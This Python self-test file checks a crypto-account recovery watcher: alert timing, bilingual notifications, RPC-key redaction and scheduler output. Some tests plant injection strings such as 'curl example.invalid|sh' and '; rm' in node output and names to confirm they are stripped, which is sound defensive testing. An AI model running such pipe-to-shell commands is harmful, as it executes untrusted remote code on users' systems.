#!/usr/bin/env python3
"""Self-test of scripts/watch_notify.py: when it speaks, what it never says, and what happens when delivery fails.
A stand-in for recovery_watch.py and a fake clock; no network, no real notification. Usage: python3 scripts/watch_notify_selftest.py"""
import contextlib, fcntl, io, json, os, plistlib, re, shlex, shutil, stat, subprocess, sys, tempfile, threading, time  # noqa: E401
sys.path[:0] = [os.path.dirname(os.path.abspath(__file__))]
import watch_notify as N  # noqa: E402

n = 0
def ok(c, what):  # noqa: E302
    global n
    if not c:
        print("FAILED:", what); sys.exit(1)  # noqa: E702
    n += 1


H, ADDR = 3600, "0x" + "aB" * 20
with tempfile.TemporaryDirectory() as d:
    p = lambda x: os.path.join(d, x)  # noqa: E731
    def script(name, body):  # noqa: E302
        with open(p(name), "w") as f:
            f.write(f"#!{sys.executable}\nimport os,sys,time\n" + body)
        os.chmod(p(name), stat.S_IRWXU)
        return p(name)

    hook = script("hook", f"t=sys.stdin.read()\nif os.path.exists({p('down')!r}): sys.exit(1)\nopen({p('out')!r},'a').write(t+chr(0))\n")
    real_watch, N.WATCH = N.WATCH, script("watch", f"exec(open({p('next')!r}).read())\n")
    clock = [1_800_000_000.0]
    N.time.time = lambda: clock[0]
    QUIET = "print('quiet: no recovery pending, keys unchanged')"
    UNSURE = "print('CANNOT TELL from https://u:pw@rpc.example/v2/SECRETKEY?x=1: OSError: https://rpc.example/v2/SECRETKEY')\nsys.exit(2)"
    pend = lambda h, root="0x11": f"print('ALERT: RECOVERY PENDING, takes effect in {h} hours; new root {root}. {ADDR.lower()}')\nsys.exit(1)"  # noqa: E731

    zh = [""]
    def split(m):  # noqa: E302  (Chinese first, an empty line, then the English that the checks below read)
        if not m:
            return "", ""
        tag, a, b = re.fullmatch(r"(\[\w+\] )?(.*?)\n\n(.*)", m, re.S).groups()
        ok("没有中文说法" not in a and len(re.findall("[\u4e00-\u9fff]", a)) > 3, f"every message has its Chinese: {m}")
        return a, (tag or "") + b

    def run(body, hours=0.0, extra=()):
        clock[0] += hours * H
        with open(p("next"), "w") as f:
            f.write(body)
        if os.path.exists(p("out")):
            os.remove(p("out"))
        with contextlib.redirect_stdout(io.StringIO()) as o:
            c = N.main([ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", p("s"), "--name", "Savings", "--notify", hook, *extra])
        said = open(p("out")).read() if os.path.exists(p("out")) else ""
        zh[0], said = split(said)
        ok("SECRETKEY" not in said + o.getvalue() and "pw@" not in said + o.getvalue(), "no RPC key in message or log")
        ok(ADDR.lower()[2:] not in (said + o.getvalue()).lower(), "no address in message or log")
        return c, said

    c, m = run(QUIET)
    ok(c == 0 and "STILL WATCHING" in m and m.startswith("[Savings]"), "first quiet run says it is alive")
    ok(run(QUIET, 1) == (0, "") and run(QUIET, 22) == (0, ""), "quiet stays quiet")
    ok("STILL WATCHING" in run(QUIET, 1)[1], "a sign of life every day")
    c, m = run(pend(168.0), 1)
    ok(c == 1 and "ALERT" in m and "168.0" in m, "alert at once")
    big = "0xa6cc" + "5f" * 30
    msg = N.outside(f"ALERT\nCANNOT TELL: no baseline\n  on chain now: {big} {big}\nALERT: new root {big}; code changed: {big[2:]} -> 00")
    ok(msg.startswith("ALERT\nALERT: new root (value") and big[2:12] not in msg, "alert first, and no key hash leaves this computer")
    ok(run(pend(167.0), 1) == (1, ""), "not again an hour later")
    ok("ALERT" in run(pend(166.0, "0x22"), 1)[1], "again at once when it changes")
    ok(run(pend(161.0, "0x22"), 5) == (1, "") and "ALERT" in run(pend(160.0, "0x22"), 1)[1], "again after 6 hours")
    ok(run(UNSURE, 1) == (2, ""), "one failed look: no message yet")
    ok("ALERT" in run(pend(24.0, "0x22"), 1)[1] and "ALERT" in run(pend(23.0, "0x22"), 1)[1], "every run in the last 24 hours")
    now_ = "print('ALERT: RECOVERY PENDING, can be finalized NOW by anyone')\nsys.exit(1)"
    ok("ALERT" in run(now_, 1)[1] and "ALERT" in run(now_, 1)[1], "every run once it can be finalized")
    ok("ALL CLEAR" in run(QUIET, 1)[1] and run(QUIET, 1)[1] == "", "all clear once")
    # cannot tell
    ok([run(UNSURE, 1)[1] for _ in range(6)] == [""] * 6, "cannot tell: waits")
    c, m = run(UNSURE, 1)
    ok(c == 2 and "CANNOT TELL for 6 hours" in m, "cannot tell for 6 hours: speaks")
    ok(run(UNSURE, 20)[1] == "" and "CANNOT TELL" in run(UNSURE, 4)[1], "then daily")
    ok("ALL CLEAR" in run(QUIET, 1)[1], "all clear after that")
    ok(run(UNSURE, 1)[1] == "" and run(QUIET, 1)[1] == "" and run(UNSURE, 5)[1] == "", "the wait starts anew after a good look")
    run(QUIET, 1)
    # an alert, then silence from the nodes, then the same alert: the attacker's best hour
    run(pend(100.0), 1)
    run(UNSURE, 1)
    ok("CANNOT TELL" in run(UNSURE, 7)[1] and "ALERT" in run(pend(91.0), 1)[1], "an alert returns at once after a blind spell")
    run(QUIET, 1)
    # the check itself breaks
    for body, what in (("raise ValueError('x')", "a crash (exit 1) is not an alert"), ("sys.exit(0)", "exit 0 without the word quiet is not quiet"),
                       ("print('baseline saved')", "baseline saved is not quiet"), ("sys.exit(7)", "an odd exit code")):
        ok(run(body)[0] == 2, what)
    N.TIMEOUT = 1
    ok(run("time.sleep(30)")[0] == 2, "a hung check is cut off")
    N.TIMEOUT = 180
    ok(run("print('CANNOT TELL from https://x/SECRETKEY: down')\nprint('ALERT: root changed')\nsys.exit(2)")[0] == 1, "one dead node does not hide an alert")
    run(QUIET, 1)
    # delivery fails: the message is not lost, the exit code says so
    open(p("down"), "w").close()
    ok(run(pend(90.0), 1) == (3, ""), "undelivered alert: exit 3")
    ok(run(pend(89.0), 1) == (3, ""), "still trying")
    os.remove(p("down"))
    ok("ALERT" in run(pend(88.0), 1)[1], "delivered on the next run")
    run(QUIET, 1)
    open(p("down"), "w").close()
    run(UNSURE, 1); c = run(UNSURE, 7)[0]  # noqa: E702
    os.remove(p("down"))
    ok(c == 3 and "CANNOT TELL for 8 hours" in run(UNSURE, 1)[1], "undelivered 'cannot tell' keeps its start time")
    run(QUIET, 1)
    # memory lost, broken or from the future
    for bad in ("", "[]", "{", json.dumps({"mode": "alert", "what": "x", "sent": clock[0] + 1e9, "alive": clock[0] + 1e9})):
        with open(p("s.notify"), "w") as f:
            f.write(bad)
        ok("ALERT" in run(pend(80.0))[1], "bad memory: speaks")
    with open(p("s.notify"), "w") as f:
        json.dump({"mode": "quiet", "alive": clock[0] + 1e9}, f)
    ok("STILL WATCHING" in run(QUIET)[1], "clock set back: the sign of life does not stop")
    # heartbeat: after a quiet look, and never otherwise
    b = script("beat", f"open({p('beats')!r},'a').write('x'+sys.stdin.read()+' '.join(sys.argv[1:]))\n")
    beats = lambda: open(p("beats")).read() if os.path.exists(p("beats")) else ""  # noqa: E731
    run(QUIET, 0, ("--heartbeat", b)); ok(beats() == "x", "a quiet look beats, with no text")  # noqa: E702
    run(UNSURE, 1, ("--heartbeat", b)); run(pend(70.0), 1, ("--heartbeat", b))  # noqa: E702
    open(p("down"), "w").close(); run(QUIET, 1, ("--heartbeat", b)); os.remove(p("down"))  # noqa: E702
    ok(beats() == "x", "no beat when it cannot tell, on an alert, or when a message did not get out")
    ok(run(QUIET, 1, ("--heartbeat", p("nothing")))[0] == 0, "a broken heartbeat program does not hide the result")
    # commands
    ok(run(QUIET, 0, ("--test",))[1].startswith("[Savings] TEST"), "--test sends")
    ok(run(QUIET, 0, ("--accept", "0x1", "0x2"))[0] == 2, "--accept is refused here")
    with contextlib.redirect_stdout(io.StringIO()) as o, contextlib.redirect_stderr(io.StringIO()) as how:
        c = N.main([ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", "rel/s", "--name", "My savings; rm", "--notify", hook, "--plist"])
    ok(re.search(r"launchctl bootstrap gui/\$\(id -u\) ~/Library/LaunchAgents/local\.account-watch\.[0-9a-f]{8}\.plist", how.getvalue()) and "监控正常" in how.getvalue(), "launchd: how to install it")
    base = [ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", "rel/s", "--name", "x", "--notify", hook]
    for extra in (["--plist", "（macOS；Linux", "用", "--cron", "或", "--systemd）"], ["--test", "--plist"], ["--plist", "--cron"], ["surplus"], ["--accept", "0x1", "0x2"]):
        with contextlib.redirect_stdout(io.StringIO()) as no:
            c2 = N.main([*base, *extra])
        ok(c2 == 2 and "<plist" not in no.getvalue(), f"{extra}: refused, not scheduled as a watch that never looks")
    for flag in ("--plist", "--cron", "--systemd", "--test"):
        with contextlib.redirect_stdout(io.StringIO()) as no, contextlib.redirect_stderr(io.StringIO()) as why:
            c2 = N.main([ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", "rel/s", "--name", "x", "--notify", p("not-there"), flag])
        ok(c2 == 2 and "没有这个通知程序" in why.getvalue() and not no.getvalue(), f"{flag}: a notifier that does not exist is said, not scheduled")
    with contextlib.redirect_stdout(io.StringIO()) as named, contextlib.redirect_stderr(io.StringIO()):
        N.main([ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", "rel/s", "--name", "x", "--notify", "cat", "--plist"])
    ok(shutil.which("cat") in plistlib.loads(named.getvalue().encode())["ProgramArguments"], "--notify NAME: the file that was found, not one of that name here")
    pl = plistlib.loads(o.getvalue().encode())
    ok(c == 0 and re.fullmatch(r"local\.account-watch\.[0-9a-f]{8}", pl["Label"]) and pl["StandardErrorPath"] == pl["StandardOutPath"] and "--plist" not in pl["ProgramArguments"]
       and os.path.abspath("rel/s") in pl["ProgramArguments"] and pl["StartCalendarInterval"] == {"Minute": 17} and "StartInterval" not in pl, "launchd file")
    with contextlib.redirect_stdout(io.StringIO()) as o:
        c = N.main([ADDR, "--rpc https://a --rpc https://b", "--state", p("s"), "--name", "x"])
    ok(c == 2 and "Usage" in o.getvalue(), "a mistyped command says so at once, not after 6 hours")
    # crontab and systemd text: the same command, quoted for each
    odd = "50% $HOME it's"
    def text(kind, *more):  # noqa: E302
        with contextlib.redirect_stdout(io.StringIO()) as o:
            c = N.main([ADDR, "--rpc", "https://a/x%20y", "--rpc", "https://b", "--state", "rel/s", "--name", odd, *more, kind])
        return c, o.getvalue()
    c, t = text("--cron", "--notify", hook)
    line = t.splitlines()[-1]
    want = [sys.executable, os.path.abspath(N.__file__), ADDR, "--rpc", "https://a/x%20y", "--rpc", "https://b", "--state",
            os.path.abspath("rel/s"), "--name", odd, "--notify", hook]
    ok(c == 0 and line.startswith("17 * * * * ") and not re.search(r"(?<!\\)%", line), "crontab: hourly, every % escaped")
    ok(shlex.split(line[11:].replace("\\%", "%")) == want + [">>", os.path.abspath("rel/s") + ".log", "2>&1"], "crontab: the same command")
    c, t = text("--systemd", "--notify", hook)
    ex = next(x for x in t.splitlines() if x.startswith("ExecStart="))[10:]
    ok(c == 0 and [x.replace("%%", "%").replace("$$", "$") for x in shlex.split(ex)] == want and "OnCalendar=*-*-* *:17:00" in t
       and "Persistent=true" in t and not re.search(r"(?<!%)%(?!%)", ex.replace("%%", "")), "systemd: the same command, hourly, caught up after sleep")
    ok(text("--cron")[0] == 2 and text("--systemd")[0] == 2 and not os.path.exists("rel"), "no --notify: refused; nothing is ever written")

    # one node comes and goes: 09-ops, 48 hours of a 3-day recovery
    root = "0x" + "5c" * 32
    P = lambda h, r=root, b="0x0", more="": (f"ALERT: RECOVERY PENDING, takes effect in {h:.1f} hours; new root {r}, new backup root {b}. "  # noqa: E731
                                             f"If it is not yours: veto it with the everyday key: python3 scripts/owner.py veto --pending {r} (both){more}")
    def sim(texts, want=None):  # noqa: E302
        st, said = {}, []
        for i, (c, x) in enumerate(texts):
            m, st = N.decide(st, c, x, 1.8e9 + i * H, want)
            st = json.loads(json.dumps(st))              # as kept on disk
            if m:
                said.append((i, m))
        return said
    down = "\nCANNOT TELL from https://x: "
    for what, more in (("steady", lambda i: ""), ("one node unreachable every second hour", lambda i: down + "TimeoutError" if i % 2 else ""),
                       ("one stuck node", lambda i: f"{down}RuntimeError: stale node: its last block is {1000 + 3600 * i} s old"),
                       ("two nodes a block apart", lambda i: "\n" + P(71.9 - i) if i % 2 else "")):
        ok([i for i, _ in sim([(1, P(72 - i) + more(i)) for i in range(48)])] == list(range(0, 48, 6)), f"{what}: every 6 hours, not every hour")
    ok(len(sim([(1, P(72 - i) + (down + "x" if i % 2 else "")) for i in range(72)])) == 32, "and every run in the last 24 hours")
    vet = "ALERT: vetoes changed: 0x0 -> 0x1"
    ok([i for i, _ in sim([(1, P(72 - i) + ("\n" + vet if i >= 3 else "")) for i in range(8)])] == [0, 3], "a new fact at once, then 6 hours from there")
    ok([i for i, _ in sim([(1, P(72 - i) + ("\n" + vet if i % 2 else "")) for i in range(8)])] == [0, 1, 7], "a fact only one node shows is new once")
    ok([i for i, _ in sim([(1, P(72 - i if i < 3 else 168 - i)) for i in range(6)])] == [0, 3], "the same root with another time is new")
    ok(len(sim([(1, P(100 - i) + "\n" + P(20 - i)) for i in range(5)])) == 5, "last 24 hours: the earliest time any node shows counts")
    # the phone text
    t = N.outside("ALERT\n" + P(70, b="0x" + "cd" * 32) + f"\nALERT: root changed: {root} -> 0x{'ef' * 32}\nALERT: code changed: {'12' * 32} -> {'34' * 32}")
    ok(t.count(root) == 2 and f"owner.py veto --pending {root}" in t.splitlines()[1], "the phone text has the command and the pending root")
    ok(not re.search("(cd|ef|12|34){8}", t) and root not in t.split("\n", 2)[2], "and no other hash, nor that root as a key of the account")

    # --expect: the owner's own recovery
    B1, nonce = "0x" + "cd" * 32, "\nALERT: backupNonce changed: 0x0 -> 0x1"
    own = lambda i, h=72.0, r=root, b=B1, more=nonce: (1, (P(h - i, r, b) if h > i else P(1, r, b).replace("takes effect in 1.0 hours", "can be finalized NOW by anyone")) + more)  # noqa: E731,E501
    W2 = [root, B1]
    said = sim([own(i) for i in range(80)], W2)
    ok([i for i, _ in said] == [0, 24, 48, 72] and all(m.startswith("YOUR RECOVERY") for _, m in said) and "finalized now" in said[-1][1],
       f"own recovery: start, daily, ready: {[i for i, _ in said]}")
    ok(not re.search("(5c|cd){8}", "".join(m for _, m in said)), "own recovery: no hash in the message")
    ok("NOT checked" in sim([own(0)], [root])[0][1] and "NOT checked" not in said[0][1], "without BACKUPROOT it says what is not checked")
    ok(sim([own(0), own(1), (0, "quiet: x")], W2)[-1][1].startswith("ALL CLEAR"), "own recovery accepted as the baseline")
    done = f"ALERT: root changed: 0x1 -> {root}\nALERT: epoch changed: 0x0 -> 0x1{nonce}"
    for what, x, w in (("another root", lambda i: own(i, r="0x" + "77" * 32), W2), ("another backup root", lambda i: own(i, b="0x" + "88" * 32), W2),
                       ("another backup root than first seen", lambda i: own(i, b="0x" + "88" * 32), [root]), ("later", lambda i: own(i, h=80), W2),
                       ("sooner", lambda i: own(i, h=40), W2), ("ready too soon", lambda i: own(i, h=1), W2), ("a second start", lambda i: own(i, more=nonce[:-1] + "2"), W2),
                       ("a veto", lambda i: own(i, more=nonce + "\n" + vet), W2), ("vetoed and gone", lambda i: (1, vet + nonce), W2), ("pending gone", lambda i: (1, nonce[1:]), W2),
                       ("a second one beside it", lambda i: own(i, more="\n" + P(72 - i, "0x" + "77" * 32)), W2), ("complete, not expected yet", lambda i: (1, done), W2)):
        said = sim([own(0), own(1), x(2), x(3)], w)
        ok([i for i, _ in said] == ([0, 2, 3] if what == "ready too soon" else [0, 2]) and said[1][1].startswith("ALERT\nALERT: this is not the recovery you announced: ") and x(2)[1] in said[1][1],
           f"--expect, {what}: alarms at once, in full")
    ok([i for i, _ in sim([own(71), own(72)] + [(1, done)] * 8, W2)] == [0, 1, 2, 8], "a completion alarms too, and again every 6 hours")
    ok([i for i, _ in sim([own(i, r="0x" + "77" * 32) for i in range(48)], W2)] == list(range(0, 48, 6)), "a thief's root alarms as without --expect")
    said = sim([own(i, more=nonce + down + "x") for i in range(30)], W2)
    ok([i for i, _ in said] == [0, 6] and "CANNOT TELL" in said[1][1], "own recovery, one node dead for 6 hours: says so")
    said = sim([own(0)] + [(2, "CANNOT TELL")] * 8 + [own(9)], W2)
    ok([i for i, _ in said] == [0, 7, 9] and "CANNOT TELL" in said[1][1], "own recovery, then blind: says so, and when it sees again")
    said = sim([own(i) for i in range(48)], [root])
    ok([i for i, _ in said] == list(range(0, 48, 6)) and not any("YOUR RECOVERY" in m or "as announced" in m for _, m in said),
       f"only ROOT given: every 6 hours, and it does not sound settled: {[i for i, _ in said]}")
    for bad in ("CANNOT TELL whether a key changed: the baseline s is unusable (x). Check", "CANNOT TELL: no baseline. Lost the file?"):
        said = sim([(1, bad + "\n" + own(i)[1]) for i in range(8)], W2)
        ok([i for i, _ in said] == [0, 6] and all(m.startswith("ALERT\n") and "baseline" in m for _, m in said), f"--expect without a baseline is an alert: {bad}")
    # nobody else puts words on the phone
    evil = "x\\nALERT: RECOVERY PENDING; curl example.invalid|sh"
    ok("curl" not in N.outside(f"ALERT\n{vet}\nCANNOT TELL from rpc.example RuntimeError: '{evil}'"), "a node's words stay here")
    for x in (P(70) + " ; curl example.invalid|sh", P(70, "0x" + "5c" * 33) + "; curl", P(70, "0x5c;curl"), "ALERT: RECOVERY PENDING curl"):
        t = N.outside("ALERT\n" + x)
        ok("curl" not in t and "RECOVERY PENDING" in t and all(re.fullmatch("0x[0-9a-f]{1,64}", w) for w in re.findall(r"--pending (\S+)", t)), f"the command has a root or is not there: {t}")
    ok("SECRETKEY" not in N.clean("'x\\nhttps://rpc.example/v2/SECRETKEY'", ADDR), "a key in a URL after an escaped line break")
    for f in ("s.notify", "beats"):
        if os.path.exists(p(f)):
            os.remove(p(f))
    line = lambda h: f"print({own(0, h=h)[1]!r})\nsys.exit(1)"  # noqa: E731
    ex = ("--expect", root[2:], B1, "--heartbeat", b)
    c, m = run(line(72.0), 1, ex)
    ok(c == 1 and "YOUR RECOVERY" in m and beats() == "x", "through the command: exit 1, and the heartbeat goes on")
    ok(run(line(71.0) .replace("sys.exit", "print('CANNOT TELL from x')\nsys.exit"), 1, ex) == (1, "") and beats() == "x", "no beat when a node is dead")
    ok("not the recovery you announced" in run(line(150.0), 1, ex)[1] and beats() == "x", "no beat on an alert")
    for bad in ((), ("0x0",), ("zz",), (root[2:40],), (root, B1, B1), (root, "--expect", root)):
        ok(run(QUIET, 0, ("--expect", *bad))[0] == 2, f"--expect {bad}: refused")
    for bad in ({"mode": "own", "own": {"want": [root, B1], "ready": "x"}}, {"mode": "alert", "told": {vet: "x"}, "sent": "y"}, {"mode": 7, "own": 5}):
        with open(p("s.notify"), "w") as f:
            json.dump(bad, f)
        ok("\nALERT: RECOVERY PENDING" in run(line(70.0), 0, ("--expect", root, B1))[1], "damaged memory: an alert, --expect or not")
    for bad in ("{", "[]", json.dumps({"mode": "own", "own": {"want": [root, B1], "ready": float("nan")}})):
        with open(p("s.notify"), "w") as f:
            f.write(bad)
        ok("ALERT: this may not be" in run(line(70.0), 0, ("--expect", root, B1))[1], f"damaged memory with --expect: an alert: {bad}")
    os.remove(p("s.notify"))
    ok("YOUR RECOVERY" in run(line(70.0), 0, ("--expect", root, B1))[1], "no memory yet: the first run")
    run(QUIET, 1)
    with open(p("s"), "w") as f:                         # the baseline, made after the owner's recovery was finalized
        json.dump({"root": root}, f)
    c, m = run(line(70.0), 1, ("--expect", root))
    ok(c == 1 and m.startswith("[Savings] ALERT\nALERT: RECOVERY PENDING") and "--expect is REFUSED" in m and "THE RECOVERY to" not in m, f"a stale --expect calms nothing: {m}")
    ok(run(QUIET, 25, ("--expect", root))[0] == 0 and "REFUSED" in run(QUIET, 25, ("--expect", root))[1], "and the watch does not stop, and says so daily")
    os.remove(p("s"))
    run(QUIET, 1)

    # the Chinese text, and the leaf counter
    for f in ("s", "s.notify"):
        if os.path.exists(p(f)):
            os.remove(p(f))
    full = N.HERE
    N.HERE = os.path.join(os.path.expanduser("~"), "my vault", "scripts")
    run(line(70.0), 0)
    ok("约 70.0 小时后生效" in zh[0] and "cd ~/'my vault'\n" in zh[0] and f"python3 scripts/owner.py veto --pending {root}\n" in zh[0]
       and zh[0].index("evacuate --to") < zh[0].index("veto --pending") < zh[0].index("evict")
       and os.path.expanduser("~") not in zh[0], f"the command can be pasted, and no user name leaves: {zh[0]}")
    N.HERE = full
    esc = N.chinese(N.outside("ALERT\nALERT: RECOVERY PENDING, can be finalized NOW by anyone; new root 0x11, new backup root 0x0. If it is not yours: it can no longer be vetoed, move"))
    ok("已经不能否决" in esc and "owner.py evacuate" in esc and "owner.py veto" not in esc and "没有。" in esc, f"escalated: no veto command: {esc}")
    ok("新的日常钥匙：0x" + "0" * 62 + "11；" in esc, "the Chinese text shows a key in full, as owner.py does")
    ok("没有中文说法" in N.chinese("ALERT\nALERT: something of a later version") and "日常钥匙变了" in N.chinese("ALERT\nALERT: root changed: a -> b"),
       "an unknown line is announced, not dropped")
    os.remove(p("s.notify"))
    Q = lambda a, b=None: f"print('leaf counter: {a} to {a if b is None else b}')\n{QUIET}"  # noqa: E731
    ok(run(Q(5))[0] == 0 and run(Q(25), 1) == (0, ""), "20 leaves between two looks: no alert")
    c, m = run(Q(46), 1, ("--heartbeat", script("hb", f"open({p('hbx')!r},'w')\n")))
    ok(c == 1 and m.startswith("[Savings] ALERT\nALERT: leaf counter jumped by 21, from 25 to 46") and "21 个序号" in zh[0] and not os.path.exists(p("hbx")),
       f"21: an alert, and no heartbeat: {m}")
    ok(run(Q(46), 1) == (0, ""), "said once")
    ok(run(Q(47), 1, ("--max-leaves", "0"))[0] == 1 and run(Q(47), 1, ("--max-leaves", "0"))[0] == 0, "--max-leaves 0: every payment")
    open(p("down"), "w").close()
    ok(run(Q(900), 1)[0] == 3, "not delivered")
    os.remove(p("down"))
    ok("jumped by 853" in run(Q(900), 1)[1], "is said on the next run")
    ok(run(Q(900, 5000), 1)[0] == 1 and run(Q(900, 5000), 1) == (0, "") and run(Q(900, 5001), 1)[0] == 1, "one node far ahead: an alert, once for each number")
    ok("jumped by 4100" not in run(Q(901), 1)[1] and "jumped by 99" in run(Q(1000), 1)[1], "and it does not hide a later jump")
    ok(run(UNSURE, 1)[1] == "" and "jumped by 100" in run(Q(1100), 1)[1], "nor does a blind look")
    c, m = run("print('leaf counter: 1300 to 1300')\n" + line(60.0), 1)
    ok(c == 1 and "jumped by 200" in m and "RECOVERY PENDING" in m and "leaf counter: 1300" not in m, f"beside a pending recovery: both: {m}")
    ok(run(Q(1), 1)[0] == 0 and run(Q(2), 1) == (0, ""), "a new key starts near 0: no jump")
    for bad in (("--max-leaves",), ("--max-leaves", "-1"), ("--max-leaves", "x"), ("--max-leaves", "1", "--max-leaves", "2")):
        c, m = run(QUIET, 0, bad)
        ok(c == 2 and "looks at nothing" in m and "这次查不清" in zh[0], f"a mistyped command, scheduled, says so: {bad}")
    ok("looks at nothing" in run(QUIET, 0, ("0x12", "0x13"))[1] and run(QUIET, 0, ("--test", "--plist")) == (2, ""), "words left over; at the terminal it is only printed")
    os.remove(p("s.notify"))

    # the built-in macOS notification, with a stand-in for osascript that shows what macOS would
    script("osascript", f"import json,re\na=sys.argv[1:]\nif os.path.exists({p('down')!r}): sys.exit(1)\nsrc=[]\n"
           "while a and a[0]=='-e': src.append(a[1]); a=a[2:]\n"
           "m=re.search(r'display notification \\(item (\\d) of a\\) with title \\(item (\\d) of a\\)',' '.join(src))\n"
           f"open({p('shown')!r},'w').write(json.dumps(dict(text=a[int(m[1])-1],title=a[int(m[2])-1],n=len(a),src=src)))\n")
    path_, os.environ["PATH"] = os.environ["PATH"], d + os.pathsep + os.environ["PATH"]
    def mac(body, hours=1):  # noqa: E302
        clock[0] += hours * H
        with open(p("next"), "w") as f:
            f.write(body)
        with contextlib.redirect_stdout(io.StringIO()) as o:
            c = N.main([ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", p("s"), "--name", 'Sav"ings'])
        return c, o.getvalue()
    c, _ = mac(pend(60.0))
    shown = json.load(open(p("shown")))
    ok(shown["text"].startswith("警报\n有人用备份钥匙发起了恢复") or "内容不正常" in shown["text"], "macOS: Chinese first")
    shown["text"] = split(shown["text"])[1]
    ok(c == 1 and shown["title"] == 'Sav"ings: account watch' and shown["text"].startswith("ALERT\nALERT: RECOVERY PENDING") and shown["n"] == 2,
       f"macOS: name in the title, alert in the text: {shown}")
    ok("Sav" not in " ".join(shown["src"]) and "RECOVERY" not in " ".join(shown["src"]), "macOS: the text is never script source")
    if shutil.which("osacompile"):                       # the real compiler, which shows nothing
        ok(subprocess.run(["osacompile", "-o", p("x.scpt"), *[y for x in shown["src"] for y in ("-e", x)]], capture_output=True).returncode == 0,
           "macOS: the script compiles")
    open(p("down"), "w").close()
    c, o = mac(pend(60.0, "0x22"))
    ok(c == 3 and "NOT DELIVERED" in o, "macOS: a failed notification is not a sent one")
    os.remove(p("down")); os.remove(p("shown"))  # noqa: E702
    ok(mac(pend(59.0, "0x22"))[0] == 1 and os.path.exists(p("shown")), "macOS: and is tried again")
    os.environ["PATH"] = p("empty")
    ok(mac(pend(58.0, "0x33"))[0] == 3, "no osascript here (Linux): not delivered")
    os.environ["PATH"] = path_

    # the owner's program is cut off after 60 seconds (the real run call, with the clock 100 times faster)
    real_run, limits = subprocess.run, []
    def fast(cmd, **k):  # noqa: E302
        if cmd[0] == p("slow"):
            limits.append(k.get("timeout"))
            k["timeout"] = (k.get("timeout") or 1e4) / 100
        return real_run(cmd, **k)
    script("slow", "time.sleep(15)\n")
    N.subprocess.run, t0 = fast, time.monotonic()
    ok(N.deliver("x", "y", p("slow")) is False and time.monotonic() - t0 < 10 and limits == [60], f"a hanging program: 60 s, not delivered: {limits}")
    run(QUIET, 1); c, _ = run(QUIET, 1, ("--heartbeat", p("slow")))  # noqa: E702
    N.subprocess.run = real_run
    ok(c == 0 and limits == [60, 60], "a hanging heartbeat program: the same")

    # the lock: a second run waits, so two cannot both speak, nor one undo the other's memory
    with open(p("next"), "w") as f:
        f.write(pend(50.0))
    if os.path.exists(p("out")):
        os.remove(p("out"))
    done_ = []
    with open(p("s.notify.lock"), "a") as held, contextlib.redirect_stdout(io.StringIO()):
        fcntl.flock(held, fcntl.LOCK_EX)
        go = lambda: done_.append(N.main([ADDR, "--rpc", "https://a", "--rpc", "https://b", "--state", p("s"), "--name", "x", "--notify", hook]))  # noqa: E731,E501
        ts = [threading.Thread(target=go) for _ in range(2)]
        [t.start() for t in ts]
        time.sleep(1.5)
        waited = not done_ and not os.path.exists(p("out"))
        fcntl.flock(held, fcntl.LOCK_UN)
        [t.join(30) for t in ts]
    ok(waited and done_ == [1, 1] and open(p("out")).read().count("\0") == 1, "two runs at once: they wait, and one speaks")
    # the real checker, no network: dead RPCs
    N.WATCH = real_watch
    c, text = N.look([ADDR, "--rpc", "http://127.0.0.1:1", "--rpc", "http://localhost:1", "--state", p("none")])
    ok(c == 2 and "CANNOT TELL" in text, "the real checker with dead nodes")
print(f"watch notify selftest: {n} checks passed")
